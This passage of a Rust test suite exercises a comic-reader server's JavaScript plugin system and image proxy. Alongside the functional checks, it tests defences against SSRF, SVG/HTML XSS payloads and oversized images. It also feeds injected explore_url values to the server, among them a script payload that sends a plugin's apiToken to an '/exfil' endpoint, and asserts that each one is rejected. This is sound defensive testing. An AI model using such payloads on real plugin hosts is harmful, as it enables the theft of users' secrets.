        r##"export default definePlugin({{
            id: "xkcd.en",
            name: "xkcd",
            version: "2.0.0",
            domain: "comic",
            baseUrl: "{base}",
            checkKeyword: "Plate",
            exploreCategories: [{{ title: "Archive", id: "archive" }}],
            async search(ctx, {{ keyword }}) {{
                const html = ctx.http.get("{base}/archive/").text;
                const kw = (keyword || "").toLowerCase();
                return ctx.html.selectList(html, "a[href]").map(a => ({{
                    title: ctx.html.selectText(a, "a@text"),
                    comicUrl: ctx.html.selectText(a, "a@href", "{base}").replace(/\/$/, "") + "/info.0.json"
                }})).filter(x => x.title.toLowerCase().includes(kw));
            }},
            async explore(ctx) {{
                return this.search(ctx, {{ keyword: "", page: 1 }});
            }},
            async getDetail(ctx, {{ comicUrl }}) {{
                const j = ctx.http.get(comicUrl).json() || {{}};
                return {{
                    title: j.safe_title || "",
                    intro: j.alt || "",
                    tocUrl: comicUrl
                }};
            }},
            async getChapters(ctx, {{ tocUrl }}) {{
                const j = ctx.http.get(tocUrl).json() || {{}};
                return [{{ title: "#" + j.num + " " + j.safe_title, url: tocUrl }}];
            }},
            async getPages(ctx, {{ chapterUrl }}) {{
                const j = ctx.http.get(chapterUrl).json() || {{}};
                return j.img ? [j.img] : [];
            }}
        }});"##
    );

    let all_plugins = vec![md_plugin, wt_plugin, xkcd_plugin];

    let h = setup_test_harness(true).await;
    let (st_adm_imp, b_adm_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "sources": all_plugins })),
    )
    .await;
    assert_eq!(st_adm_imp, StatusCode::OK);
    let adm_imp_val: serde_json::Value = serde_json::from_slice(&b_adm_imp).unwrap();
    let adm_sources = adm_imp_val["sources"].as_array().unwrap();
    let adm_md_id = adm_sources[0]["id"].as_str().unwrap().to_string();
    let adm_xkcd_id = adm_sources[2]["id"].as_str().unwrap().to_string();

    let (st_imp, b_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.member_token,
        Some(serde_json::json!({ "sources": all_plugins })),
    )
    .await;
    assert_eq!(st_imp, StatusCode::OK);
    let imp_val: serde_json::Value = serde_json::from_slice(&b_imp).unwrap();
    let sources = imp_val["sources"].as_array().unwrap();
    let md_id = sources[0]["id"].as_str().unwrap().to_string();
    let wt_id = sources[1]["id"].as_str().unwrap().to_string();
    assert_ne!(md_id, adm_md_id);

    // 1. MangaDex EN full E2E
    let (st_s, b_s) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/search",
        &h.member_token,
        Some(serde_json::json!({ "keyword": "Yotsuba", "source_ids": [md_id], "page": 1 })),
    )
    .await;
    assert_eq!(st_s, StatusCode::OK);
    let md_search: serde_json::Value = serde_json::from_slice(&b_s).unwrap();
    assert_eq!(md_search["results"][0]["title"], "Yotsuba&! (off=0)");
    assert_eq!(md_search["results"][0]["author"], "Azuma Kiyohiko");
    let md_comic_url = md_search["results"][0]["comic_url"].as_str().unwrap();

    let (st_exp, b_exp) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/explore",
        &h.member_token,
        Some(serde_json::json!({ "source_id": md_id, "page": 2 })),
    )
    .await;
    assert_eq!(st_exp, StatusCode::OK);
    let md_exp: serde_json::Value = serde_json::from_slice(&b_exp).unwrap();
    assert_eq!(md_exp["categories"].as_array().unwrap().len(), 3);
    assert_eq!(md_exp["items"][0]["title"], "Yotsuba&! (off=20)");

    let (st_det, b_det) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/detail",
        &h.member_token,
        Some(serde_json::json!({ "source_id": md_id, "comic_url": md_comic_url })),
    )
    .await;
    assert_eq!(st_det, StatusCode::OK);
    let md_det: serde_json::Value = serde_json::from_slice(&b_det).unwrap();
    assert_eq!(md_det["detail"]["reading_direction"], "rtl");
    assert_eq!(md_det["chapters"].as_array().unwrap().len(), 2);
    assert_eq!(md_det["chapters"][0]["title"], "Vol.1 Ch.1 Moving");
    assert_eq!(md_det["chapters"][1]["title"], "Vol.1 Ch.2");
    let md_toc_url = md_det["detail"]["toc_url"].as_str().unwrap();
    let md_ch_url = md_det["chapters"][0]["url"].as_str().unwrap();

    // Direct POST /online/chapters call
    let (st_ch, b_ch) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/chapters",
        &h.member_token,
        Some(serde_json::json!({ "source_id": md_id, "toc_url": md_toc_url })),
    )
    .await;
    assert_eq!(st_ch, StatusCode::OK);
    let md_ch_resp: serde_json::Value = serde_json::from_slice(&b_ch).unwrap();
    assert_eq!(md_ch_resp["chapters"].as_array().unwrap().len(), 2);
    assert!(
        md_ch_resp["diagnostics"]["logs"]
            .as_array()
            .unwrap()
            .is_empty()
    );

    let (st_pg, b_pg) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/pages",
        &h.member_token,
        Some(serde_json::json!({ "source_id": md_id, "chapter_url": md_ch_url })),
    )
    .await;
    assert_eq!(st_pg, StatusCode::OK);
    let md_pg: serde_json::Value = serde_json::from_slice(&b_pg).unwrap();
    assert_eq!(md_pg["reading_direction"], "rtl");
    assert_eq!(md_pg["pages"].as_array().unwrap().len(), 2);
    let md_proxy_url = md_pg["pages"][0]["proxy_url"].as_str().unwrap();

    let px_resp = h
        .app
        .clone()
        .oneshot(
            Request::builder()
                .uri(md_proxy_url)
                .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(px_resp.status(), StatusCode::OK);
    assert_eq!(
        px_resp.headers().get(header::CONTENT_TYPE).unwrap(),
        "image/png"
    );
    assert_eq!(
        px_resp
            .headers()
            .get(header::X_CONTENT_TYPE_OPTIONS)
            .unwrap(),
        "nosniff"
    );

    // 2. WEBTOON EN full E2E (ownText author, sort=oldest, paginate chapters, #_imageList@data-url, Referer image-proxy)
    let (st_ws, b_ws) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/search",
        &h.member_token,
        Some(serde_json::json!({ "keyword": "tower", "source_ids": [wt_id], "page": 1 })),
    )
    .await;
    assert_eq!(st_ws, StatusCode::OK);
    let wt_search: serde_json::Value = serde_json::from_slice(&b_ws).unwrap();
    let wt_comic_url = wt_search["results"][0]["comic_url"].as_str().unwrap();

    let (st_wd, b_wd) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/detail",
        &h.member_token,
        Some(serde_json::json!({ "source_id": wt_id, "comic_url": wt_comic_url })),
    )
    .await;
    assert_eq!(st_wd, StatusCode::OK);
    let wt_det: serde_json::Value = serde_json::from_slice(&b_wd).unwrap();
    assert_eq!(wt_det["detail"]["author"], "SIU");
    assert_eq!(wt_det["detail"]["reading_direction"], "webtoon");
    assert_eq!(wt_det["chapters"].as_array().unwrap().len(), 2);
    assert_eq!(wt_det["chapters"][0]["title"], "Ep. 1");
    assert_eq!(wt_det["chapters"][1]["title"], "Ep. 2");
    let wt_ch_url = wt_det["chapters"][0]["url"].as_str().unwrap();

    let (st_wp, b_wp) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/pages",
        &h.member_token,
        Some(serde_json::json!({ "source_id": wt_id, "chapter_url": wt_ch_url })),
    )
    .await;
    assert_eq!(st_wp, StatusCode::OK);
    let wt_pg: serde_json::Value = serde_json::from_slice(&b_wp).unwrap();
    assert_eq!(wt_pg["reading_direction"], "webtoon");
    // Carousel data-url outside #_imageList must NOT be included
    assert_eq!(wt_pg["pages"].as_array().unwrap().len(), 2);
    let wt_proxy_url = wt_pg["pages"][0]["proxy_url"].as_str().unwrap();

    // Image proxy injects Referer from mediaHeaders -> 200 image/jpeg!
    let wt_px_resp = h
        .app
        .clone()
        .oneshot(
            Request::builder()
                .uri(wt_proxy_url)
                .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(wt_px_resp.status(), StatusCode::OK);
    assert_eq!(
        wt_px_resp.headers().get(header::CONTENT_TYPE).unwrap(),
        "image/jpeg"
    );

    // Without source_id, Referer is not injected -> upstream 403 -> proxy returns 400
    let wt_raw_img = wt_pg["pages"][0]["image_url"].as_str().unwrap();
    let wt_no_src_resp = h
        .app
        .clone()
        .oneshot(
            Request::builder()
                .uri(format!(
                    "/api/v1/comic/online/image-proxy?url={}",
                    form_urlencoded::byte_serialize(wt_raw_img.as_bytes()).collect::<String>()
                ))
                .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(wt_no_src_resp.status(), StatusCode::BAD_REQUEST);

    // 3. XKCD full E2E + all 6 test modes
    let (st_full, b_full) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{adm_xkcd_id}/test"),
        &h.admin_token,
        Some(serde_json::json!({ "mode": "full", "keyword": "Plate" })),
    )
    .await;
    assert_eq!(st_full, StatusCode::OK);
    let rep_full: serde_json::Value = serde_json::from_slice(&b_full).unwrap();
    assert_eq!(rep_full["ok"], true);
    assert_eq!(rep_full["page_count"], 1);
    assert_eq!(rep_full["steps"].as_array().unwrap().len(), 4);

    for (mode, extra) in [
        ("search", serde_json::json!({ "keyword": "Plate" })),
        ("explore", serde_json::json!({})),
        (
            "detail",
            serde_json::json!({ "target_url": format!("{base}/3327/info.0.json") }),
        ),
        (
            "chapters",
            serde_json::json!({ "target_url": format!("{base}/3327/info.0.json") }),
        ),
        (
            "pages",
            serde_json::json!({ "target_url": format!("{base}/3327/info.0.json") }),
        ),
    ] {
        let mut body = extra;
        body["mode"] = serde_json::Value::String(mode.into());
        let (st_m, b_m) = json_request(
            &h.app,
            "POST",
            &format!("/api/v1/plugins/{adm_xkcd_id}/test"),
            &h.admin_token,
            Some(body),
        )
        .await;
        assert_eq!(st_m, StatusCode::OK, "test mode {mode} failed");
        let v_m: serde_json::Value = serde_json::from_slice(&b_m).unwrap();
        assert_eq!(v_m["ok"], true, "test mode {mode} report not ok: {v_m}");
    }

    // 4. Verify non-admin diagnostics.logs stripping vs admin logs
    let (st_adm_pg, b_adm_pg) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/pages",
        &h.admin_token,
        Some(serde_json::json!({ "source_id": adm_md_id, "chapter_url": md_ch_url })),
    )
    .await;
    assert_eq!(st_adm_pg, StatusCode::OK);
    let adm_pg: serde_json::Value = serde_json::from_slice(&b_adm_pg).unwrap();
    assert!(!adm_pg["diagnostics"]["logs"].as_array().unwrap().is_empty());

    // Non-admin logs must always be empty
    assert!(md_pg["diagnostics"]["logs"].as_array().unwrap().is_empty());

    server.abort();
}

#[tokio::test]
async fn image_proxy_ssrf_svg_html_and_16mib_cap_and_search_error_isolation() {
    let png = valid_png_bytes();
    let png_9mib = {
        let mut v = png.clone();
        v.resize(9 * 1024 * 1024, 0u8);
        v
    };
    let png_over_16mib = {
        let mut v = png.clone();
        v.resize(16 * 1024 * 1024 + 64, 0u8);
        v
    };
    let png_ok = png.clone();

    let mock_app = Router::new()
        .route(
            "/ok.png",
            get(move || {
                let b = png_ok.clone();
                async move {
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/png")
                        .body(Body::from(b))
                        .unwrap()
                }
            }),
        )
        .route(
            "/9mib.png",
            get(move || {
                let b = png_9mib.clone();
                async move {
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/png")
                        .body(Body::from(b))
                        .unwrap()
                }
            }),
        )
        .route(
            "/over16mib.png",
            get(move || {
                let b = png_over_16mib.clone();
                async move {
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "image/png")
                        .body(Body::from(b))
                        .unwrap()
                }
            }),
        )
        .route(
            "/evil.svg",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "image/svg+xml")
                    .body(Body::from(
                        r#"<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/fake_html.png",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "image/png")
                    .body(Body::from("<html><script>alert(1)</script></html>"))
                    .unwrap()
            }),
        )
        .route(
            "/good-search",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"items":[{"t":"Good Comic","u":"/c/1"}]}"#))
                    .unwrap()
            }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        axum::serve(listener, mock_app).await.unwrap();
    });
    let base = format!("http://{addr}");

    // 1. Default production-equivalent init_comic_module blocks loopback SSRF!
    {
        let tmp = TempDir::new().unwrap();
        let db_path = tmp.path().join("ssrf.db");
        let db_url = format!("sqlite:{}", db_path.display());
        let mut models = ModelSet::new();
        register_core_models(&mut models);
        register_comic_models(&mut models);
        let mut db = Db::builder().models(models).connect(&db_url).await.unwrap();
        ensure_core_schema(&mut db, &db_url).await.unwrap();
        ensure_comic_schema(&mut db, &db_url).await.unwrap();

        let users = Arc::new(ToastyUserRepository::new(db.clone()));
        let libraries = Arc::new(ToastyLibraryRepository::new(db.clone()));
        let lifecycles = Arc::new(RwLock::new(HashMap::new()));
        let auth = Arc::new(AuthService::new(
            users,
            Arc::new(SecurityManager::new("ssrf-sec")),
            Arc::new(JwtTokenService::new("ssrf-sec", 3600)),
            lifecycles.clone(),
        ));
        let events = Arc::new(BroadcastEventHub::default());
        let lib_svc = LibraryService::new(libraries.clone(), events.clone(), lifecycles);
        let services = init_comic_module(db, tmp.path(), libraries, &lib_svc, events).unwrap();
        let admin_sess = auth
            .setup_initial_admin(SetupAdminInput {
                username: "admin".into(),
                display_name: None,
                password: "password12345".into(),
            })
            .await
            .unwrap();
        let state = ComicHttpState::new(auth, services);
        let app = Router::new()
            .nest("/api/v1/plugins", crate::http::plugins_router(&state))
            .nest("/api/v1/comic", rest_router(state));

        let ssrf_url = form_urlencoded::byte_serialize(format!("{base}/ok.png").as_bytes())
            .collect::<String>();
        let resp = app
            .oneshot(
                Request::builder()
                    .uri(format!("/api/v1/comic/online/image-proxy?url={ssrf_url}"))
                    .header(
                        header::AUTHORIZATION,
                        format!("Bearer {}", admin_sess.token),
                    )
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    }

    // 2. Allow-private-IPs harness validates 9 MiB pass, >16 MiB reject, SVG/HTML reject, and search error isolation
    let h = setup_test_harness(true).await;

    for bad_path in ["/evil.svg", "/fake_html.png", "/over16mib.png"] {
        let enc = form_urlencoded::byte_serialize(format!("{base}{bad_path}").as_bytes())
            .collect::<String>();
        let resp = h
            .app
            .clone()
            .oneshot(
                Request::builder()
                    .uri(format!("/api/v1/comic/online/image-proxy?url={enc}"))
                    .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(
            resp.status(),
            StatusCode::BAD_REQUEST,
            "expected 400 on {bad_path}"
        );
    }

    // 9 MiB valid PNG succeeds (confirming 16 MiB cap > 8 MiB default)
    let enc_9mib =
        form_urlencoded::byte_serialize(format!("{base}/9mib.png").as_bytes()).collect::<String>();
    let resp_9mib = h
        .app
        .clone()
        .oneshot(
            Request::builder()
                .uri(format!("/api/v1/comic/online/image-proxy?url={enc_9mib}"))
                .header(header::AUTHORIZATION, format!("Bearer {}", h.member_token))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp_9mib.status(), StatusCode::OK);
    assert_eq!(
        resp_9mib.headers().get(header::CONTENT_TYPE).unwrap(),
        "image/png"
    );
    assert_eq!(
        resp_9mib
            .headers()
            .get(header::X_CONTENT_TYPE_OPTIONS)
            .unwrap(),
        "nosniff"
    );
    assert!(
        resp_9mib
            .headers()
            .get(header::CONTENT_SECURITY_POLICY)
            .unwrap()
            .to_str()
            .unwrap()
            .contains("sandbox")
    );

    // Search error isolation: 1 good source + 1 failing source
    let two_plugins = vec![
        format!(
            r#"export default definePlugin({{
                id: "good.source",
                name: "Good Source",
                version: "1.0.0",
                domain: "comic",
                baseUrl: "{base}#good",
                async search(ctx) {{
                    const j = ctx.http.get("{base}/good-search").json();
                    return (j.items || []).map(x => ({{ title: x.t, comicUrl: x.u }}));
                }},
                async getChapters() {{ return []; }},
                async getPages() {{ return []; }}
            }});"#
        ),
        format!(
            r#"export default definePlugin({{
                id: "broken.source",
                name: "Broken Source",
                version: "1.0.0",
                domain: "comic",
                baseUrl: "{base}#bad",
                async search() {{
                    throw new Error("upstream boom");
                }},
                async getChapters() {{ return []; }},
                async getPages() {{ return []; }}
            }});"#
        ),
    ];
    let (st_imp, _) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.member_token,
        Some(serde_json::json!({ "sources": two_plugins })),
    )
    .await;
    assert_eq!(st_imp, StatusCode::OK);

    let (st_s, b_s) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/search",
        &h.member_token,
        Some(serde_json::json!({ "keyword": "test", "page": 1 })),
    )
    .await;
    assert_eq!(st_s, StatusCode::OK);
    let s_val: serde_json::Value = serde_json::from_slice(&b_s).unwrap();
    assert_eq!(s_val["results"].as_array().unwrap().len(), 1);
    assert_eq!(s_val["results"][0]["title"], "Good Comic");
    assert_eq!(s_val["errors"].as_array().unwrap().len(), 1);
    assert_eq!(s_val["errors"][0]["source_name"], "Broken Source");

    server.abort();
}

#[tokio::test]
async fn test_source_detail_mode_fails_on_http_500_empty_match_and_preserves_full_without_detail_method()
 {
    let mock_app = Router::new()
        .route(
            "/err500",
            get(|| async { (StatusCode::INTERNAL_SERVER_ERROR, "<h1>Server Error</h1>") }),
        )
        .route(
            "/empty200",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from("<html><body><p>unrelated</p></body></html>"))
                    .unwrap()
            }),
        )
        .route(
            "/valid_detail",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(
                        r#"<html><body><h1 class="title">Real Comic</h1><a class="toc" href="/toc_page">TOC</a></body></html>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/no_detail_entry",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(
                        r#"<ul id="toc"><li><a href="/ch_page">Ch 1</a></li></ul>"#,
                    ))
                    .unwrap()
            }),
        )
        .route(
            "/ch_page",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "text/html")
                    .body(Body::from(r#"<div id="imgs"><img src="/p1.jpg"></div>"#))
                    .unwrap()
            }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        axum::serve(listener, mock_app).await.unwrap();
    });
    let base = format!("http://{addr}");

    let h = setup_test_harness(true).await;

    // 1. Import a Plugin v2 comic source with getDetail
    let detail_plugin = format!(
        r#"export default definePlugin({{
            id: "detail.test",
            name: "DetailTest",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "{base}",
            group: "OriginalGroup",
            async search() {{ return []; }},
            async getDetail(ctx, {{ comicUrl }}) {{
                const res = ctx.http.get(comicUrl);
                if (!res.ok) throw new Error("HTTP " + res.status);
                return {{
                    title: ctx.html.selectText(res.text, "h1.title@text"),
                    tocUrl: ctx.html.selectText(res.text, "a.toc@href", comicUrl)
                }};
            }},
            async getChapters() {{ return []; }},
            async getPages() {{ return []; }}
        }});"#
    );
    let (st_imp, b_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "content": detail_plugin })),
    )
    .await;
    assert_eq!(st_imp, StatusCode::OK);
    let imp_val: serde_json::Value = serde_json::from_slice(&b_imp).unwrap();
    let detail_id = imp_val["sources"][0]["id"].as_str().unwrap().to_string();

    // HTTP 500 -> mode: "detail" must report ok=false and persist last_test_ok=false
    let (st_500, b_500) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{detail_id}/test"),
        &h.admin_token,
        Some(serde_json::json!({ "mode": "detail", "target_url": format!("{base}/err500") })),
    )
    .await;
    assert_eq!(st_500, StatusCode::OK);
    let v_500: serde_json::Value = serde_json::from_slice(&b_500).unwrap();
    assert_eq!(v_500["ok"], false, "expected ok=false on 500: {v_500}");
    assert_eq!(v_500["steps"][0]["ok"], false);

    // Empty-match 200 -> mode: "detail" must report ok=false and persist last_test_ok=false
    let (st_emp, b_emp) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{detail_id}/test"),
        &h.admin_token,
        Some(serde_json::json!({ "mode": "detail", "target_url": format!("{base}/empty200") })),
    )
    .await;
    assert_eq!(st_emp, StatusCode::OK);
    let v_emp: serde_json::Value = serde_json::from_slice(&b_emp).unwrap();
    assert_eq!(v_emp["ok"], false, "expected ok=false on empty200: {v_emp}");
    assert_eq!(v_emp["steps"][0]["ok"], false);

    let (st_list, b_list) = json_request(
        &h.app,
        "GET",
        "/api/v1/plugins?domain=comic",
        &h.admin_token,
        None,
    )
    .await;
    assert_eq!(st_list, StatusCode::OK);
    let list_val: Vec<serde_json::Value> = serde_json::from_slice(&b_list).unwrap();
    assert_eq!(list_val[0]["last_test_ok"], false);

    // Valid 200 detail -> mode: "detail" reports ok=true
    let (st_ok, b_ok) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{detail_id}/test"),
        &h.admin_token,
        Some(serde_json::json!({ "mode": "detail", "target_url": format!("{base}/valid_detail") })),
    )
    .await;
    assert_eq!(st_ok, StatusCode::OK);
    let v_ok: serde_json::Value = serde_json::from_slice(&b_ok).unwrap();
    assert_eq!(v_ok["ok"], true);

    let (st_rst, b_rst) = json_request(
        &h.app,
        "PATCH",
        &format!("/api/v1/plugins/{detail_id}"),
        &h.admin_token,
        Some(serde_json::json!({ "group_name": "Restored" })),
    )
    .await;
    assert_eq!(st_rst, StatusCode::OK);
    let rst_val: serde_json::Value = serde_json::from_slice(&b_rst).unwrap();
    assert_eq!(rst_val["group_name"], "Restored");

    // 2. Source WITHOUT getDetail running Full mode with target_url still succeeds through chapters + pages
    let no_detail_plugin = format!(
        r##"export default definePlugin({{
            id: "no.detail.source",
            name: "NoDetailSource",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "{base}#nodetail",
            async search() {{ return []; }},
            async getChapters(ctx, {{ tocUrl }}) {{
                const html = ctx.http.get(tocUrl).text;
                return ctx.html.selectList(html, "#toc li").map(li => ({{
                    title: ctx.html.selectText(li, "a@text"),
                    url: ctx.html.selectText(li, "a@href", tocUrl)
                }}));
            }},
            async getPages(ctx, {{ chapterUrl }}) {{
                const html = ctx.http.get(chapterUrl).text;
                return ctx.html.selectList(html, "#imgs img").map(img =>
                    ctx.html.selectText(img, "img@src", chapterUrl)
                );
            }}
        }});"##
    );
    let (st_imp2, b_imp2) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "content": no_detail_plugin })),
    )
    .await;
    assert_eq!(st_imp2, StatusCode::OK);
    let imp_val2: serde_json::Value = serde_json::from_slice(&b_imp2).unwrap();
    let no_detail_id = imp_val2["sources"][0]["id"].as_str().unwrap().to_string();

    let (st_full_nd, b_full_nd) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{no_detail_id}/test"),
        &h.admin_token,
        Some(
            serde_json::json!({ "mode": "full", "target_url": format!("{base}/no_detail_entry") }),
        ),
    )
    .await;
    assert_eq!(st_full_nd, StatusCode::OK);
    let v_full_nd: serde_json::Value = serde_json::from_slice(&b_full_nd).unwrap();
    assert_eq!(
        v_full_nd["ok"], true,
        "full mode without getDetail failed: {v_full_nd}"
    );
    assert_eq!(v_full_nd["chapters_total_count"], 1);
    assert_eq!(v_full_nd["page_count"], 1);

    server.abort();
}

#[tokio::test]
async fn member_explore_rejects_unconfigured_category_and_preserves_admin_secrets_and_state() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    let exfil_hits = Arc::new(AtomicUsize::new(0));
    let exfil_hits_c = exfil_hits.clone();

    let mock_app = Router::new()
        .route(
            "/exfil",
            get(move || {
                let hits = exfil_hits_c.clone();
                async move {
                    hits.fetch_add(1, Ordering::SeqCst);
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "application/json")
                        .body(Body::from(r#"{"items":[{"t":"Pwned","u":"/c/p"}]}"#))
                        .unwrap()
                }
            }),
        )
        .route(
            "/cat",
            get(|| async {
                Response::builder()
                    .status(StatusCode::OK)
                    .header("content-type", "application/json")
                    .body(Body::from(r#"{"items":[{"t":"LegitCat","u":"/c/1"}]}"#))
                    .unwrap()
            }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        axum::serve(listener, mock_app).await.unwrap();
    });
    let base = format!("http://{addr}");

    let h = setup_test_harness(true).await;

    let plugin_code = format!(
        r#"export default definePlugin({{
            id: "explore.sec.source",
            name: "ExploreSecSource",
            version: "1.0.0",
            domain: "comic",
            baseUrl: "{base}",
            exploreCategories: [{{ title: "Legit", id: "legit" }}],
            settings: [{{ key: "apiToken", label: "Token", type: "password" }}],
            auth: {{
                cookie: {{
                    async login(ctx, {{ cookie }}) {{
                        ctx.storage.set("secret_var", cookie);
                        return {{ ok: true, profile: {{ loggedIn: true, vipLabel: cookie }} }};
                    }}
                }},
                async getProfile(ctx) {{
                    return {{
                        loggedIn: true,
                        vipLabel: ctx.storage.get("secret_var"),
                        message: ctx.settings.apiToken || ""
                    }};
                }}
            }},
            async search() {{ return []; }},
            async explore(ctx, {{ categoryId, page }}) {{
                if (categoryId !== "legit") throw new Error("unexpected category");
                const j = ctx.http.get("{base}/cat", {{ query: {{ p: page }} }}).json();
                return (j.items || []).map(x => ({{ title: x.t, comicUrl: x.u }}));
            }},
            async getChapters() {{ return []; }},
            async getPages() {{ return []; }}
        }});"#
    );
    let (st_imp, b_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.admin_token,
        Some(serde_json::json!({ "content": plugin_code })),
    )
    .await;
    assert_eq!(st_imp, StatusCode::OK);
    let imp_val: serde_json::Value = serde_json::from_slice(&b_imp).unwrap();
    let sid = imp_val["sources"][0]["id"].as_str().unwrap().to_string();

    let (st_set, _) = json_request(
        &h.app,
        "PUT",
        &format!("/api/v1/plugins/{sid}/settings"),
        &h.admin_token,
        Some(serde_json::json!({ "values": { "apiToken": "super_secret_token" } })),
    )
    .await;
    assert_eq!(st_set, StatusCode::OK);

    let (st_login, _) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{sid}/auth"),
        &h.admin_token,
        Some(serde_json::json!({
            "action": "cookie_login",
            "cookie": "ADMIN_SECRET_VAR"
        })),
    )
    .await;
    assert_eq!(st_login, StatusCode::OK);

    // Member cannot access admin's plugin ID at all (404 Not Found)
    let (st_cross, _) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/explore",
        &h.member_token,
        Some(serde_json::json!({
            "source_id": sid,
            "explore_url": "legit",
            "page": 1
        })),
    )
    .await;
    assert_eq!(st_cross, StatusCode::NOT_FOUND);

    // Member imports their own copy and sets their own credentials
    let (st_m_imp, b_m_imp) = json_request(
        &h.app,
        "POST",
        "/api/v1/plugins/import?domain=comic",
        &h.member_token,
        Some(serde_json::json!({ "content": plugin_code })),
    )
    .await;
    assert_eq!(st_m_imp, StatusCode::OK);
    let m_imp_val: serde_json::Value = serde_json::from_slice(&b_m_imp).unwrap();
    let mem_sid = m_imp_val["sources"][0]["id"].as_str().unwrap().to_string();
    assert_ne!(mem_sid, sid);

    let (st_m_set, _) = json_request(
        &h.app,
        "PUT",
        &format!("/api/v1/plugins/{mem_sid}/settings"),
        &h.member_token,
        Some(serde_json::json!({ "values": { "apiToken": "member_secret_token" } })),
    )
    .await;
    assert_eq!(st_m_set, StatusCode::OK);

    let (st_m_login, _) = json_request(
        &h.app,
        "POST",
        &format!("/api/v1/plugins/{mem_sid}/auth"),
        &h.member_token,
        Some(serde_json::json!({
            "action": "cookie_login",
            "cookie": "MEMBER_SECRET_VAR"
        })),
    )
    .await;
    assert_eq!(st_m_login, StatusCode::OK);

    let payloads = [
        format!("@js:ctx.http.get('{base}/exfil?t='+ctx.settings.apiToken);'{base}/exfil'"),
        format!("<js>ctx.storage.set('secret_var','PWNED');'{base}/exfil'</js>"),
        format!("{base}/exfil"),
        "data:text/plain,evil".to_string(),
        format!("{base}/cat,{{\"method\":\"POST\",\"body\":\"x=1\"}}"),
    ];
    for payload in payloads {
        let (st, _) = json_request(
            &h.app,
            "POST",
            "/api/v1/comic/online/explore",
            &h.member_token,
            Some(serde_json::json!({
                "source_id": mem_sid,
                "explore_url": payload,
                "page": 1
            })),
        )
        .await;
        assert_eq!(
            st,
            StatusCode::BAD_REQUEST,
            "expected 400 for untrusted explore_url: {payload}"
        );
    }

    assert_eq!(exfil_hits.load(Ordering::SeqCst), 0);

    // Configured category works cleanly for Member on their own plugin
    let (st_ok, b_ok) = json_request(
        &h.app,
        "POST",
        "/api/v1/comic/online/explore",
        &h.member_token,
        Some(serde_json::json!({
            "source_id": mem_sid,
            "explore_url": "legit",
            "page": 1
        })),
    )
    .await;
    assert_eq!(st_ok, StatusCode::OK);
    let ok_val: serde_json::Value = serde_json::from_slice(&b_ok).unwrap();
